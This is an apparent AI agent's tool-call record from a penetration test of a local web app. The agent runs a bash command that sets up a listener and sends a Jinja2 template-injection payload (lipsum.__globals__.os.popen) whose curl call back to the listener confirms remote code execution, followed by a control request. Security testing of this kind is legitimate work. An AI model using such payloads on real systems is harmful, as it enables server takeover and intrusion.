# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"带外盲注验证: 在本机 9001 端口起监听, 用模板内 os.popen 发起 curl 回连, 记录是否收到请求与路径","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\nrm -f /tmp/oob.log\npython3 -m http.server 9001 --bind 0.0.0.0 \u003e /tmp/oob.log 2\u003e\u00261 \u0026\nLPID=$!\nsleep 1.5\necho \"listener_pid=$LPID\"\nP='(lipsum.__globals__.os.popen(\"curl -s -m 5 http://127.0.0.1:9001/oob-test-777\").read()|length) or 3'\necho \"payload=$P\"\ncurl -s -o /tmp/oob_resp.html -w 'status=%{http_code} time=%{time_total}\\n' -G --data-urlencode \"term=$P\" \"$U\"\necho \"rows=$(grep -c '\u003ctr\u003e' /tmp/oob_resp.html || true)\"\nsleep 1\necho '=== listener log ==='\ncat /tmp/oob.log\nkill $LPID 2\u003e/dev/null || true\nwait $LPID 2\u003e/dev/null || true\necho '=== control: true (no curl) ==='\ncurl -s -o /dev/null -w 'status=%{http_code} time=%{time_total}\\n' -G --data-urlencode \"term=(lipsum.__globals__.os.popen('true').read()|length) or 3\" \"$U\"","timeout":60},"identifier":"oob_listener_test"}
```

